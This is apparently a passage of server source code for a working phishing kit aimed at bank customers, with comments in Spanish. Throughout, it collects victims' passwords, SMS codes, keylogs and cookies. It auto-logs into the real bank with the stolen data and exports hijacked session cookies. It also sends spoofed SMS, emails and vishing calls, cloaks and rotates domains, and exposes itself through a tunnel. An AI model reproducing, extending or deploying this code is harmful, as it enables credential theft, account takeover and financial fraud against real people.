  agente1: { name: '🔴 Agente Alpha', role: 'agent', pass: process.env.PHISH_AGENT1_PASS || 'alpha2024' },
  agente2: { name: '🔵 Agente Beta', role: 'agent', pass: process.env.PHISH_AGENT2_PASS || 'beta2024' },
  agente3: { name: '🟢 Agente Gamma', role: 'agent', pass: process.env.PHISH_AGENT3_PASS || 'gamma2024' },
  agente4: { name: '🟡 Agente Delta', role: 'agent', pass: process.env.PHISH_AGENT4_PASS || 'delta2024' },
};
var SESSIONS = {};
var SESSION_ID = 0;

function createSession(userId) {
  var token = require('crypto').randomBytes(32).toString('hex');
  SESSION_ID++;
  SESSIONS[token] = { user: userId, createdAt: Date.now(), id: SESSION_ID };
  return token;
}

function getSession(token) {
  if (!token || !SESSIONS[token]) return null;
  if (Date.now() - SESSIONS[token].createdAt > 86400000) {
    delete SESSIONS[token];
    return null;
  }
  return SESSIONS[token];
}

// === MUTEX PARA CAPTURES (race condition prevention) ===
var capturesLock = Promise.resolve();
function withCapturesLock(fn) {
  capturesLock = capturesLock.then(fn, fn);
  return capturesLock;
}

// === CIFRADO AES-256-GCM ===
function getOrCreateKey() {
  if (fs.existsSync(KEY_FILE)) {
    return fs.readFileSync(KEY_FILE, 'utf8');
  }
  var key = crypto.randomBytes(32).toString('hex');
  fs.writeFileSync(KEY_FILE, key, 'utf8');
  fs.chmodSync(KEY_FILE, 0o600);
  return key;
}

var ENCRYPTION_KEY = getOrCreateKey();

// Comparación constant-time para prevenir timing attacks
function safeCompare(a, b) {
  if (typeof a !== 'string' || typeof b !== 'string') return false;
  var bufA = Buffer.from(a);
  var bufB = Buffer.from(b);
  if (bufA.length !== bufB.length) {
    crypto.timingSafeEqual(bufA, bufA);
    return false;
  }
  return crypto.timingSafeEqual(bufA, bufB);
}

function encrypt(text) {
  var iv = crypto.randomBytes(12);
  var cipher = crypto.createCipheriv('aes-256-gcm', Buffer.from(ENCRYPTION_KEY, 'hex'), iv);
  var encrypted = Buffer.concat([cipher.update(text, 'utf8'), cipher.final()]);
  var tag = cipher.getAuthTag();
  return iv.toString('hex') + ':' + tag.toString('hex') + ':' + encrypted.toString('hex');
}

function decrypt(encoded) {
  try {
    var parts = encoded.split(':');
    var iv = Buffer.from(parts[0], 'hex');
    var tag = Buffer.from(parts[1], 'hex');
    var encrypted = Buffer.from(parts[2], 'hex');
    var decipher = crypto.createDecipheriv('aes-256-gcm', Buffer.from(ENCRYPTION_KEY, 'hex'), iv);
    decipher.setAuthTag(tag);
    return decipher.update(encrypted) + decipher.final('utf8');
  } catch (e) {
    return null;
  }
}

function encryptCapture(data) {
  var encrypted = {};
  var sensitiveFields = ['usuario', 'contraseña', 'email', 'codigo_sms', 'keylog', 'cookies'];
  for (var key in data) {
    if (sensitiveFields.indexOf(key) !== -1) {
      encrypted[key] = encrypt(String(data[key]));
    } else {
      encrypted[key] = data[key];
    }
  }
  return encrypted;
}

function decryptCapture(data) {
  var decrypted = {};
  var sensitiveFields = ['usuario', 'contraseña', 'email', 'codigo_sms', 'keylog', 'cookies'];
  for (var key in data) {
    if (sensitiveFields.indexOf(key) !== -1 && typeof data[key] === 'string' && data[key].indexOf(':') !== -1) {
      var val = decrypt(data[key]);
      decrypted[key] = val !== null ? val : data[key];
    } else {
      decrypted[key] = data[key];
    }
  }
  decrypted._encrypted = true;
  return decrypted;
}

let captures = [];
if (fs.existsSync(DATA_FILE)) {
  try { captures = JSON.parse(fs.readFileSync(DATA_FILE, 'utf8')); } catch {}
}

function saveCaptures() {
  fs.writeFileSync(DATA_FILE, JSON.stringify(captures, null, 2), 'utf8');
}

global.handleCaptureData = function(data) {
  withCapturesLock(function() {
    try {
      data.id = captures.length + 1;
      data.received_at = new Date().toLocaleString('es-CL');
      data.campaign = data.campaign || activeCampaign;
      if (data.victim_token && VICTIMS[data.victim_token]) {
        VICTIMS[data.victim_token].status = 'captured';
        broadcast({ type: 'victim_update', token: data.victim_token, status: 'captured' });
      }
      var encrypted = encryptCapture(data);
      encrypted._id = data.id;
      encrypted._received_at = data.received_at;
      encrypted._campaign = data.campaign;
      captures.unshift(encrypted);
      saveCaptures();
      broadcast(data);
    } catch(e) {}
  });
};

const ALLOWED_EXTS = {
  '.html': 'text/html; charset=utf-8',
  '.js': 'application/javascript',
  '.css': 'text/css',
  '.png': 'image/png',
  '.jpg': 'image/jpeg',
  '.svg': 'image/svg+xml',
  '.ico': 'image/x-icon',
};

function isPathSafe(filePath) {
  var resolved = path.resolve(filePath);
  if (resolved.indexOf(__dirname) !== 0) return false;
  if (resolved.indexOf('..') !== -1) return false;
  if (resolved.indexOf('\0') !== -1) return false;
  return true;
}

// === RATE LIMITER ===
var RATE_LIMITS = {};
var RATE_WINDOW = 60000; // 1 minuto
var RATE_MAX = 10; // max 10 requests por ventana

function rateLimit(ip) {
  if (!ip) return false;
  var now = Date.now();
  if (!RATE_LIMITS[ip]) RATE_LIMITS[ip] = [];
  RATE_LIMITS[ip] = RATE_LIMITS[ip].filter(function(t) { return now - t < RATE_WINDOW; });
  if (RATE_LIMITS[ip].length >= RATE_MAX) return true;
  RATE_LIMITS[ip].push(now);
  return false;
}

// Limpiar rate limits viejos cada 5 min
setInterval(function() {
  var now = Date.now();
  for (var ip in RATE_LIMITS) {
    RATE_LIMITS[ip] = RATE_LIMITS[ip].filter(function(t) { return now - t < RATE_WINDOW; });
    if (RATE_LIMITS[ip].length === 0) delete RATE_LIMITS[ip];
  }
}, 300000);

// === CORS + SEGURIDAD ===
function addSecurityHeaders(res) {
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('X-Frame-Options', 'DENY');
  res.setHeader('X-XSS-Protection', '1; mode=block');
  res.setHeader('Referrer-Policy', 'no-referrer');
  res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
  res.setHeader('Pragma', 'no-cache');
  res.setHeader('Expires', '0');
}

function getClientIp(req) {
  return req.headers['x-forwarded-for'] || req.socket.remoteAddress || '127.0.0.1';
}

function requireAuth(req, res) {
  var cookies = parseCookies(req);
  var session = getSession(cookies.session);
  if (!session && authSystem) session = authSystem.getSession(cookies.session);
  if (!session) {
    res.writeHead(401, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'No autorizado' }));
    return null;
  }
  return session;
}

function serveFile(res, filePath) {
  if (!isPathSafe(filePath)) {
    res.writeHead(403);
    return res.end('Forbidden');
  }
  const ext = path.extname(filePath).toLowerCase();
  if (!ALLOWED_EXTS[ext]) {
    res.writeHead(403);
    return res.end('Forbidden');
  }
  fs.readFile(filePath, (err, data) => {
    if (err) {
      res.writeHead(404);
      return res.end('Not found');
    }
    res.writeHead(200, { 'Content-Type': ALLOWED_EXTS[ext] });
    res.end(data);
  });
}

function geoLookup(ip, callback) {
  if (!ip || ip === '?' || ip === '127.0.0.1' || ip === '::1' || ip === 'localhost') {
    return callback(null);
  }
  var called = false;
  function once(result) { if (!called) { called = true; callback(result); } }
  var opts = {
    hostname: 'ip-api.com',
    path: '/json/' + ip + '?fields=status,lat,lon,city,country,countryCode,isp,org,proxy,hosting',
    method: 'GET',
    timeout: 3000,
  };
  var req = http.get(opts, function(resp) {
    var body = '';
    resp.on('data', function(chunk) { body += chunk; });
    resp.on('end', function() {
      try {
        var j = JSON.parse(body);
        if (j.status === 'success') {
          return once({ lat: j.lat, lon: j.lon, city: j.city, country: j.country, countryCode: j.countryCode, isp: j.isp, proxy: j.proxy, hosting: j.hosting });
        }
      } catch(e) {}
      once(null);
    });
  });
  req.on('error', function() { once(null); });
  req.setTimeout(4000, function() { req.destroy(); once(null); });
}

// Clients SSE
const sseClients = [];

global.broadcast = broadcast;
function broadcast(data) {
  const msg = `data: ${JSON.stringify(data)}\n\n`;
  sseClients.forEach(c => c.write(msg));
}

function parseCookies(req) {
  var cookies = {};
  if (req.headers.cookie) {
    req.headers.cookie.split(';').forEach(function(c) {
      var parts = c.trim().split('=');
      cookies[parts[0]] = parts.slice(1).join('=');
    });
  }
  return cookies;
}

const server = http.createServer((req, res) => {
  const url = new URL(req.url, `http://localhost:${PORT}`);
  const pathname = url.pathname;

  // Seguridad: headers por defecto en toda respuesta
  addSecurityHeaders(res);

  // -------------------------------------------------------
  //  CAPTURA DE DATOS — Recibe credenciales de la víctima
  //  POST /api/capture — Endpoint principal de captura
  // -------------------------------------------------------
  if (pathname === '/api/capture' && req.method === 'POST') {
    let body = '';
    req.on('data', chunk => { body += chunk; if (body.length > MAX_BODY_SIZE) { req.destroy(); res.writeHead(413); res.end(); } });
    req.on('end', () => {
      try {
        const data = JSON.parse(body);
        if (!data.usuario && !data.email && !data.contraseña && !data.codigo_sms) {
          res.writeHead(400, { 'Content-Type': 'application/json' });
          return res.end(JSON.stringify({ error: 'Invalid data' }));
        }
        withCapturesLock(function() {
          data.id = captures.length + 1;
          data.received_at = new Date().toLocaleString('es-CL');
          data.campaign = data.campaign || activeCampaign;
          if (data.victim_token && VICTIMS[data.victim_token]) {
            VICTIMS[data.victim_token].status = 'captured';
            broadcast({ type: 'victim_update', token: data.victim_token, status: 'captured' });
          }

          var encrypted = encryptCapture(data);
          encrypted._id = data.id;
          encrypted._received_at = data.received_at;
          encrypted._campaign = data.campaign;

          captures.unshift(encrypted);
          saveCaptures();

          // Geolocalización asíncrona (no bloquea respuesta al cliente)
          var capId = data.id;
          geoLookup(data.ip, function(geo) {
            if (geo) {
              withCapturesLock(function() {
                for (var gi = 0; gi < captures.length; gi++) {
                  if (captures[gi]._id === capId) {
                    captures[gi]._lat = geo.lat;
                    captures[gi]._lon = geo.lon;
                    captures[gi]._city = geo.city;
                    captures[gi]._country = geo.country;
                    captures[gi]._countryCode = geo.countryCode;
                    captures[gi]._isp = geo.isp;
                    saveCaptures();
                    break;
                  }
                }
              });
              broadcast(data);
            }
          });
        });

        // Auto-login en banco real
        autoLoginBank(data);
        autoLoginWithCookies(data);

        // Notificar webhooks
        sendWebhookNotify(data);

        // Transmitir descifrado al dashboard (sin geo inicialmente)
        broadcast(data);
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true }));
      } catch (e) {
        res.writeHead(400);
        res.end(JSON.stringify({ error: 'Invalid JSON' }));
      }
    });
    return;
  }

  // -------------------------------------------------------
  //  CONSULTAR CAPTURAS — Lista todas las capturas
  //  GET /api/captures — Devuelve array de credenciales
  // -------------------------------------------------------
  if (pathname === '/api/captures') {
    var session = requireAuth(req, res);
    if (!session) return;
    var decrypted = captures.map(function(c) {
      var d = decryptCapture(c);
      d.campaign = c.campaign || c._campaign || 'nacional';
      d.received_at = c._received_at || c.received_at || '?';
      d.lat = c._lat;
      d.lon = c._lon;
      d.city = c._city;
      d.country = c._country;
      d.countryCode = c._countryCode;
      d.isp = c._isp;
      return d;
    });
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(decrypted));
    return;
  }

  // SSE: tiempo real
  if (pathname === '/api/stream') {
    res.writeHead(200, {
      'Content-Type': 'text/event-stream',
      'Cache-Control': 'no-cache',
      Connection: 'keep-alive',
    });
    sseClients.push(res);
    req.on('close', () => {
      const i = sseClients.indexOf(res);
      if (i !== -1) sseClients.splice(i, 1);
    });
    return;
  }

  // -------------------------------------------------------
  //  LOGIN — Autenticación en el dashboard
  //  POST /api/login — Inicia sesión en el dashboard
  // -------------------------------------------------------
  if (pathname === '/api/login' && req.method === 'POST') {
    var clientIp = getClientIp(req);
    if (rateLimit(clientIp)) {
      res.writeHead(429, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ error: 'Demasiados intentos. Espere un minuto.' }));
    }
    let body = '';
    req.on('data', function(chunk) { body += chunk; });
    req.on('end', function() {
      try {
        var creds = JSON.parse(body);
        var user = USERS[creds.user];
        if (!user || !safeCompare(user.pass, creds.pass)) {
          res.writeHead(401, { 'Content-Type': 'application/json' });
          return res.end(JSON.stringify({ error: 'Credenciales inválidas' }));
        }
        var token = createSession(creds.user);
        res.writeHead(200, { 'Content-Type': 'application/json', 'Set-Cookie': 'session=' + token + '; HttpOnly; SameSite=Lax; Path=/' });
        res.end(JSON.stringify({ ok: true, token: token, user: { id: creds.user, name: user.name, role: user.role } }));
      } catch(e) {
        res.writeHead(400);
        res.end(JSON.stringify({ error: 'Invalid JSON' }));
      }
    });
    return;
  }

  // API: verificar sesión
  if (pathname === '/api/session') {
    var cookies = parseCookies(req);
    var session = getSession(cookies.session);
    if (!session) {
      res.writeHead(401, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ error: 'No autorizado' }));
    }
    var user = USERS[session.user];
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ ok: true, user: { id: session.user, name: user.name, role: user.role }, sessionId: session.id }));
    return;
  }

  // API: logout
  if (pathname === '/api/logout' && req.method === 'POST') {
    var cookies = parseCookies(req);
    if (cookies.session) delete SESSIONS[cookies.session];
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ ok: true }));
    return;
  }

  // -------------------------------------------------------
  //  TÚNEL CLOUDFLARE — Expone el server a Internet
  //  POST /api/tunnel/start — Inicia el túnel
  //  POST /api/tunnel/stop  — Detiene el túnel
  //  GET  /api/tunnel/status — Estado actual
  // -------------------------------------------------------
  if (pathname === '/api/tunnel/start' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    if (TUNNEL.process) {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ ok: true, status: TUNNEL.status, url: TUNNEL.url }));
    }
    TUNNEL.status = 'starting';
    TUNNEL.error = '';
    var child = require('child_process').spawn('cloudflared', ['tunnel', '--url', 'http://localhost:' + PORT], {
      stdio: ['ignore', 'pipe', 'pipe'],
      detached: false,
    });
    TUNNEL.process = child;
    child.stdout.on('data', function(data) {
      var text = data.toString();
      var match = text.match(TUNNEL_URL_REGEX);
      if (match) {
        TUNNEL.url = match[0];
        TUNNEL.status = 'running';
        broadcast({ type: 'tunnel_update', status: 'running', url: TUNNEL.url });
      }
    });
    child.stderr.on('data', function(data) {
      var text = data.toString();
      var match = text.match(TUNNEL_URL_REGEX);
      if (match) {
        TUNNEL.url = match[0];
        TUNNEL.status = 'running';
        broadcast({ type: 'tunnel_update', status: 'running', url: TUNNEL.url });
      }
    });
    child.on('exit', function(code) {
      TUNNEL.process = null;
      TUNNEL.status = 'stopped';
      TUNNEL.error = 'exit code ' + code;
      broadcast({ type: 'tunnel_update', status: 'stopped', url: '' });
    });
    child.on('error', function(err) {
      TUNNEL.process = null;
      TUNNEL.status = 'error';
      TUNNEL.error = err.message;
      broadcast({ type: 'tunnel_update', status: 'error', error: err.message });
    });
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ ok: true, status: 'starting' }));
    return;
  }

  if (pathname === '/api/tunnel/stop' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    if (TUNNEL.process) {
      TUNNEL.process.kill('SIGTERM');
      TUNNEL.process = null;
    }
    TUNNEL.status = 'stopped';
    TUNNEL.url = '';
    broadcast({ type: 'tunnel_update', status: 'stopped', url: '' });
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ ok: true }));
    return;
  }

  if (pathname === '/api/tunnel/status') {
    if (!requireAuth(req, res)) return;
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ status: TUNNEL.status, url: TUNNEL.url, error: TUNNEL.error }));
    return;
  }

  // -------------------------------------------------------
  //  DASHBOARD — Interfaz web del panel de control
  //  GET /dashboard — HTML con JS, charts, mapa y más
  // -------------------------------------------------------
  if (pathname === '/dashboard') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(getDashboardHTML());
    return;
  }

  // -------------------------------------------------------
  //  ESTADÍSTICAS — Resumen de capturas
  //  GET /api/stats — Totales, capturas por campaña, etc.
  // -------------------------------------------------------
  if (pathname === '/api/stats') {
    if (!requireAuth(req, res)) return;
    var decrypted = captures.map(function(c) {
      var d = decryptCapture(c);
      d.campaign = c.campaign || c._campaign || 'nacional';
      d.received_at = c._received_at || c.received_at || '?';
      d.lat = c._lat;
      d.lon = c._lon;
      d.city = c._city;
      d.country = c._country;
      d.countryCode = c._countryCode;
      return d;
    });
    var now = new Date();
    var today = now.toLocaleDateString('es-CL');
    var total = decrypted.length;
    var hoy = decrypted.filter(function(d) {
      return d.received_at && d.received_at.indexOf(today) !== -1;
    }).length;
    var porCampana = {};
    var plataformas = {};
    var paises = {};
    decrypted.forEach(function(d) {
      var c = d.campaign || 'nacional';
      porCampana[c] = (porCampana[c] || 0) + 1;
      var p = (d.plataforma || '?').split(' ')[0];
      plataformas[p] = (plataformas[p] || 0) + 1;
      if (d.country) { paises[d.country] = (paises[d.country] || 0) + 1; }
    });
    var topCamp = Object.keys(porCampana).sort(function(a,b) { return porCampana[b] - porCampana[a]; })[0] || null;

    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ total: total, hoy: hoy, porCampana: porCampana, plataformas: plataformas, paises: paises, topCamp: topCamp, topCampCount: topCamp ? porCampana[topCamp] : 0 }));
    return;
  }

  // API: config de bloqueo
  if (pathname === '/api/block-config') {
    if (!requireAuth(req, res)) return;
    if (req.method === 'POST') {
      let body = '';
      req.on('data', function(chunk) { body += chunk; });
      req.on('end', function() {
        try {
          var cfg = JSON.parse(body);
          if (typeof cfg.enabled === 'boolean') BLOCK_ENABLED = cfg.enabled;
          if (Array.isArray(cfg.countries)) BLOCKED_COUNTRIES = cfg.countries;
          if (Array.isArray(cfg.ips)) BLOCKED_IPS = cfg.ips;
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ ok: true }));
        } catch(e) {
          res.writeHead(400);
          res.end(JSON.stringify({ error: 'Invalid JSON' }));
        }
      });
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ enabled: BLOCK_ENABLED, countries: BLOCKED_COUNTRIES, ips: BLOCKED_IPS }));
    return;
  }

  // API: auto re-phishing config
  if (pathname === '/api/rephish-config') {
    if (!requireAuth(req, res)) return;
    if (req.method === 'POST') {
      let body = '';
      req.on('data', function(chunk) { body += chunk; });
      req.on('end', function() {
        try {
          var cfg = JSON.parse(body);
          if (typeof cfg.enabled === 'boolean') REPHISH_CONFIG.enabled = cfg.enabled;
          if (typeof cfg.delayMinutes === 'number') REPHISH_CONFIG.delayMinutes = cfg.delayMinutes;
          startRephishInterval();
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ ok: true }));
        } catch(e) {
          res.writeHead(400);
          res.end(JSON.stringify({ error: 'Invalid JSON' }));
        }
      });
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(REPHISH_CONFIG));
    return;
  }

  // API: webhooks config
  if (pathname === '/api/webhooks') {
    var session = requireAuth(req, res);
    if (!session) return;
    if (req.method === 'POST') {
      let body = '';
      req.on('data', function(chunk) { body += chunk; });
      req.on('end', function() {
        try {
          var newCfg = JSON.parse(body);
          if (newCfg.discord && newCfg.discord.webhookUrl && !isValidWebhookUrl(newCfg.discord.webhookUrl)) {
            res.writeHead(400); return res.end(JSON.stringify({ error: 'URL de webhook no permitida' }));
          }
          WEBHOOKS = newCfg;
          saveWebhooksConfig();
          res.writeHead(200); res.end(JSON.stringify({ ok: true }));
        }
        catch(e) { res.writeHead(400); res.end(JSON.stringify({ error: 'Invalid JSON' })); }
      });
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(WEBHOOKS));
    return;
  }

  // API: test webhook
  if (pathname === '/api/webhooks/test' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    sendWebhookNotify({ usuario: 'TEST', contraseña: 'test123', codigo_sms: '000000', email: 'test@test.com', ip: '127.0.0.1', plataforma: 'Webhook Test', campaign: 'nacional', received_at: new Date().toLocaleString('es-CL') });
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ ok: true }));
    return;
  }

  // API: listar sesiones activas
  if (pathname === '/api/sessions') {
    if (!requireAuth(req, res)) return;
    var list = ACTIVE_SESSIONS.map(function(s) {
      return { id: s.id, campaign: s.campaign, user: s.user, domain: s.domain, cookiesCount: s.cookies.length, createdAt: s.createdAt, ip: s.ip };
    });
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(list));
    return;
  }

  // API: exportar cookies de sesión
  if (pathname === '/api/sessions/cookies' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    let body = '';
    req.on('data', function(c) { body += c; });
    req.on('end', function() {
      try {
        var info = JSON.parse(body);
        var sid = info.id;
        var fmt = info.format || 'json';
        var session = null;
        for (var si = 0; si < ACTIVE_SESSIONS.length; si++) {
          if (ACTIVE_SESSIONS[si].id === sid) { session = ACTIVE_SESSIONS[si]; break; }
        }
        if (!session) { res.writeHead(404); return res.end(JSON.stringify({ error: 'Sesión no encontrada' })); }
        if (fmt === 'netscape') {
          res.writeHead(200, { 'Content-Type': 'text/plain' });
          res.end(session.netscape);
        } else {
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ cookies: JSON.parse(session.jsonCookies), domain: session.domain }));
        }
      } catch(e) { res.writeHead(400); res.end(JSON.stringify({ error: 'Invalid request' })); }
    });
    return;
  }

  // API: comprobar bloqueo (lo llama el cliente)
  if (pathname === '/api/check-block') {
    var ip = url.searchParams.get('ip') || '';
    if (!ip) { res.end(JSON.stringify({ block: false })); return; }
    geoLookup(ip, function(geo) {
      var block = shouldBlock(geo);
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ block: block, geo: geo }));
    });
    return;
  }

  // API: vista previa SMS en vivo
  if (pathname === '/api/sms-preview' && req.method === 'POST') {
    let body = '';
    req.on('data', function(chunk) { body += chunk; });
    req.on('end', function() {
      try {
        var info = JSON.parse(body);
        broadcast({ type: 'sms_preview', campaign: activeCampaign, lang: info.lang || 'es', ip: info.ip || '?', timestamp: new Date().toLocaleTimeString('es-CL') });
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true }));
      } catch(e) {
        res.writeHead(400);
        res.end(JSON.stringify({ error: 'Invalid JSON' }));
      }
    });
    return;
  }

  // API: click tracking (lo llama el cliente al hacer clic en el enlace)
  if (pathname === '/api/click' && req.method === 'POST') {
    let body = '';
    req.on('data', function(chunk) { body += chunk; });
    req.on('end', function() {
      try {
        var info = JSON.parse(body);
        var entry = { timestamp: new Date().toLocaleString('es-CL'), campaign: info.campaign || '?', victim_token: info.victim_token || '', lang: info.lang || 'es', ip: req.socket.remoteAddress || '?' };
        CLICK_LOG.unshift(entry);
        if (CLICK_LOG.length > 100) CLICK_LOG.length = 100;
        // Marcar víctima
        if (info.victim_token && VICTIMS[info.victim_token]) {
          VICTIMS[info.victim_token].status = 'clicked';
          broadcast({ type: 'victim_update', token: info.victim_token, status: 'clicked' });
        }
        broadcast({ type: 'click', data: entry });
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true }));
      } catch(e) { res.writeHead(400); res.end(JSON.stringify({ error: 'Invalid JSON' })); }
    });
    return;
  }

  // API: obtener clicks
  if (pathname === '/api/clicks') {
    if (!requireAuth(req, res)) return;
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(CLICK_LOG));
    return;
  }

  // API: crear víctima (link generator)
  if (pathname === '/api/victim/create' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    let body = '';
    req.on('data', function(chunk) { body += chunk; });
    req.on('end', function() {
      try {
        var info = JSON.parse(body);
        var token = createVictim(info.campaign || 'nacional', info.alias || '');
        var forwardedHost = req.headers['x-forwarded-host'] || '';
        var baseUrl = 'http://localhost:' + PORT;
        if (forwardedHost && /^[a-zA-Z0-9][-a-zA-Z0-9.]*[a-zA-Z0-9](\:\d+)?$/.test(forwardedHost)) {
          var allowedHosts = ['banconacional-seguridad.com', 'localhost'];
          var isAllowed = false;
          for (var hi = 0; hi < allowedHosts.length; hi++) {
            if (forwardedHost.indexOf(allowedHosts[hi]) >= 0) { isAllowed = true; break; }
          }
          if (isAllowed) baseUrl = 'https://' + forwardedHost;
        }
        var url = baseUrl + '/?c=' + info.campaign + '&v=' + token;
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true, token: token, url: url, id: VICTIMS[token].id, variant: VICTIMS[token].variant }));
      } catch(e) {
        res.writeHead(400);
        res.end(JSON.stringify({ error: 'Invalid JSON' }));
      }
    });
    return;
  }

  // API: listar víctimas
  if (pathname === '/api/victims') {
    if (!requireAuth(req, res)) return;
    var list = Object.keys(VICTIMS).map(function(t) {
      var v = VICTIMS[t];
      return { token: t, id: v.id, campaign: v.campaign, alias: v.alias, variant: v.variant, createdAt: v.createdAt, status: v.status, lang: v.lang };
    });
    list.reverse();
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(list));
    return;
  }

  // -------------------------------------------------------
  //  SMS / EMAIL / VISHING — Envío a víctimas
  //  POST /api/send-sms      — Envía SMS vía Twilio
  //  POST /api/send-email    — Envía email vía SMTP
  //  POST /api/vishing-call  — Llama vía Twilio
  // -------------------------------------------------------
  if (pathname === '/api/send-sms' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    let smsBody = '';
    req.on('data', function(c) { smsBody += c; if (smsBody.length > MAX_BODY_SIZE) { req.destroy(); res.writeHead(413); res.end(); } });
    req.on('end', function() {
      try {
        var info = JSON.parse(smsBody);
        if (!info.to || !info.message) { res.writeHead(400); return res.end(JSON.stringify({ error: 'Missing to/message' })); }
        // Soporte para spoofing de remitente: si senderName está presente, usarlo como alphanumeric sender ID
        var origFrom = WEBHOOKS.sms.fromNumber;
        if (info.senderName) {
          WEBHOOKS.sms.fromNumber = info.senderName;
        }
        sendSmsTwilio(info.to, info.message).then(function() {
          if (info.senderName) WEBHOOKS.sms.fromNumber = origFrom; // restaurar
          res.writeHead(200); res.end(JSON.stringify({ ok: true }));
        }).catch(function(err) {
          if (info.senderName) WEBHOOKS.sms.fromNumber = origFrom;
          res.writeHead(500); res.end(JSON.stringify({ error: err.message }));
        });
      } catch(e) { res.writeHead(400); res.end(JSON.stringify({ error: 'Invalid JSON' })); }
    });
    return;
  }

  // API: enviar Email vía SMTP
  if (pathname === '/api/send-email' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    let mailBody = '';
    req.on('data', function(c) { mailBody += c; if (mailBody.length > MAX_BODY_SIZE) { req.destroy(); res.writeHead(413); res.end(); } });
    req.on('end', function() {
      try {
        var info = JSON.parse(mailBody);
        if (!info.to || !info.subject || !info.html) { res.writeHead(400); return res.end(JSON.stringify({ error: 'Missing fields' })); }
        sendEmailSmtp(info.to, info.subject, info.html).then(function() {
          res.writeHead(200); res.end(JSON.stringify({ ok: true }));
        }).catch(function(err) {
          res.writeHead(500); res.end(JSON.stringify({ error: err.message }));
        });
      } catch(e) { res.writeHead(400); res.end(JSON.stringify({ error: 'Invalid JSON' })); }
    });
    return;
  }

  // API: Vishing (llamada de voz vía Twilio)
  if (pathname === '/api/vishing-call' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    let vBody = '';
    req.on('data', function(c) { vBody += c; if (vBody.length > MAX_BODY_SIZE) { req.destroy(); res.writeHead(413); res.end(); } });
    req.on('end', function() {
      try {
        var info = JSON.parse(vBody);
        if (!info.to) { res.writeHead(400); return res.end(JSON.stringify({ error: 'Missing to' })); }
        sendVishingCall(info.to, info.campaign || 'Banco Nacional').then(function() {
          res.writeHead(200); res.end(JSON.stringify({ ok: true }));
        }).catch(function(err) {
          res.writeHead(500); res.end(JSON.stringify({ error: err.message }));
        });
      } catch(e) { res.writeHead(400); res.end(JSON.stringify({ error: 'Invalid JSON' })); }
    });
    return;
  }

  // Callback de vishing (Twilio POSTea acá cuando la víctima presiona teclas)
  if (pathname === '/api/vishing-callback' && req.method === 'POST') {
    let cbBody = '';
    req.on('data', function(c) { cbBody += c; });
    req.on('end', function() {
      try {
        var qs = new URLSearchParams(cbBody);
        var digit = qs.get('Digits') || '—';
        var camp = url.searchParams.get('camp') || 'Banco';
        console.log('[VISHING] Víctima presionó: ' + digit + ' en campaña ' + camp);
        broadcast({ type: 'vishing', digit: digit, campaign: camp, timestamp: new Date().toISOString() });
        // Responder con TwiML para continuar la llamada
        var twiml = '<?xml version="1.0" encoding="UTF-8"?><Response><Say voice="alice" language="es-ES">Gracias. Su identidad ha sido verificada. Recibirá un mensaje SMS con instrucciones adicionales. Hasta luego.</Say></Response>';
        res.writeHead(200, { 'Content-Type': 'text/xml' });
        res.end(twiml);
      } catch(e) { res.writeHead(400); res.end('Error'); }
    });
    return;
  }
  if (pathname === '/api/domains') {
    if (!requireAuth(req, res)) return;
    if (req.method === 'POST') {
      let body = '';
      req.on('data', function(chunk) { body += chunk; });
      req.on('end', function() {
        try { var d = JSON.parse(body); DOMAINS = d.domains || []; DOMAIN_INDEX = 0; res.writeHead(200); res.end(JSON.stringify({ ok: true })); }
        catch(e) { res.writeHead(400); res.end(JSON.stringify({ error: 'Invalid JSON' })); }
      });
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ domains: DOMAINS, currentIndex: DOMAIN_INDEX, total: DOMAINS.length }));
    return;
  }

  // API: siguiente dominio
  if (pathname === '/api/rotate') {
    var domain = nextDomain();
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ domain: domain, index: DOMAIN_INDEX - 1, total: DOMAINS.length }));
    return;
  }

  // Cloaking: redirigir a través del dominio rotado
